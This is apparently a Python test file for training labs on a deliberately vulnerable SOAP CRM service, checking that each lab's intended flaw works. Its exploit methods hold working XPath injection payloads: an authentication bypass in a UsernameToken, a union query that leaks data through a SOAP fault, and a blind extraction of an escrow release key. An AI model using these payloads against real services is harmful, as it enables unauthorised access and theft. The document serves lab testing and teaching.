"""End-to-end flows of the SOAP labs on the crm service (SOAP-02, SOAP-05, SOAP-07). Merged into FLOWS by test_labs.py."""
from __future__ import annotations

import re

from conftest import PASSWORD
from flows_common import Flow, TokenFlow, extract, secret_spec

BIL = "urn:nexacorp:billing:2024"
ACC = "urn:nexacorp:accounts:2022"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PASSWORD_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
FENNWICK = "accounts@fennwick-bakeries.example"     # the published customer login signs Fennwick's integration


def esc(text: str) -> str:
    """XML text content: & and < escaped (quotes stay as they are, as an integration would send them)."""
    return text.replace("&", "&amp;").replace("<", "&lt;")


def username_token(username: str, password: str) -> str:
    return (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken>'
            f"<wsse:Username>{esc(username)}</wsse:Username>"
            f'<wsse:Password Type="{PASSWORD_TEXT}">{esc(password)}</wsse:Password>'
            "</wsse:UsernameToken></wsse:Security>")


class Soap02(Flow):
    """PartnerBilling: the integration authenticates with a UsernameToken (no portal sign-in)."""
    ACTION = f"{BIL}#GetAccountStatement"
    BODY = f'<bil:GetAccountStatement xmlns:bil="{BIL}"><bil:period>2026</bil:period></bil:GetAccountStatement>'

    def statement(self, p, username, password):
        return p.soap("PartnerBilling", self.ACTION, self.BODY, header=username_token(username, password))

    def legit(self, p):
        wsdl = p.get("/soap/PartnerBilling?wsdl")
        assert wsdl.status_code == 200 and "GetAccountStatement" in wsdl.text and "UsernameToken" in wsdl.text
        r = self.statement(p, FENNWICK, PASSWORD)
        assert r.status_code == 200 and "Fennwick Bakeries Ltd" in r.text and "<bil:invoice " in r.text, r.text
        r = self.statement(p, FENNWICK, "not-the-password")
        assert r.status_code == 500 and "could not be authenticated" in r.text, r.text

    def exploit(self, p):
        r = self.statement(p, "treasury.export' or 'a'='b", "anything")
        return r.status_code == 200 and "<bil:username>treasury.export</bil:username>" in r.text \
            and "<bil:receivable " in r.text


class Soap05(TokenFlow):
    """CustomerAccounts GetInvoiceTotal: the facility reference in an AmountConversionFault detail."""
    ACTION = f"{ACC}#GetInvoiceTotal"
    UNION = "x']/@amount | /crm/finance/treasury/facility/@reference | /x[@y='"

    def total(self, p, status, customer="C-20402"):
        body = (f'<acc:GetInvoiceTotal xmlns:acc="{ACC}"><acc:customerId>{customer}</acc:customerId>'
                f"<acc:status>{esc(status)}</acc:status></acc:GetInvoiceTotal>")
        return p.soap("CustomerAccounts", self.ACTION, body, self.token(p))

    def legit(self, p):
        r = self.total(p, "paid")
        assert r.status_code == 200 and '<acc:total currency="GBP">6475.03</acc:total>' in r.text, r.text
        assert "<acc:invoiceCount>3</acc:invoiceCount>" in r.text
        assert p.soap("CustomerAccounts", self.ACTION, "<x/>").status_code == 401     # a token is required

    def exploit(self, p):
        r = self.total(p, "paid'")
        assert r.status_code == 500 and "<faultstring>" in r.text, r.text
        r = self.total(p, self.UNION)
        return r.status_code == 500 and bool(re.search(r"TRF-[A-Z0-9]{10}", r.text))


class Soap07(TokenFlow):
    """CustomerAccounts SearchAccounts: companyName in a foreign namespace skips the guard; blind extraction of the
    escrow release key, then ReleaseEscrow."""
    TARGET = "/crm/finance/escrow/instruction[@id='ESC-2026-014']/@release-key"

    def search(self, p, name, foreign=False):
        open_tag = 'x:companyName xmlns:x="urn:example"' if foreign else "acc:companyName"
        close_tag = "x:companyName" if foreign else "acc:companyName"
        body = (f'<acc:SearchAccounts xmlns:acc="{ACC}"><acc:criteria><{open_tag}>{esc(name)}</{close_tag}>'
                "</acc:criteria></acc:SearchAccounts>")
        return p.soap("CustomerAccounts", f"{ACC}#SearchAccounts", body, self.token(p))

    def release(self, p, key):
        body = (f'<acc:ReleaseEscrow xmlns:acc="{ACC}"><acc:reference>ESC-2026-014</acc:reference>'
                f"<acc:releaseKey>{esc(key)}</acc:releaseKey></acc:ReleaseEscrow>")
        return p.soap("CustomerAccounts", f"{ACC}#ReleaseEscrow", body, self.token(p))

    def legit(self, p):
        r = self.search(p, "Fennwick")
        assert r.status_code == 200 and "Fennwick Bakeries Ltd" in r.text, r.text
        r = self.search(p, "Fenn(")
        assert r.status_code == 500 and "not allowed" in r.text, r.text
        r = self.release(p, "WRONGKEY")
        assert r.status_code == 500 and "release key is not valid" in r.text, r.text

    def oracle(self, p, cond):
        r = self.search(p, f"Fennwick') and ({cond}) and contains(name,'", foreign=True)
        return r.status_code == 200 and "Fennwick Bakeries Ltd" in r.text

    def exploit(self, p):
        assert self.oracle(p, "'a'='a'") and not self.oracle(p, "'a'='b'")
        assert self.oracle(p, "name(/crm/finance/*[2])='escrow'")       # the walkthrough's mapping step
        s = secret_spec("soap-accounts-namespace-guard")
        key = extract(lambda c: self.oracle(p, c), self.TARGET, s["alphabet"], s["length"])
        r = self.release(p, key)
        return r.status_code == 200 and "<acc:status>released</acc:status>" in r.text


FLOWS: dict = {
    "soap-billing-usernametoken": Soap02(),
    "soap-accounts-fault-detail": Soap05(),
    "soap-accounts-namespace-guard": Soap07(),
}
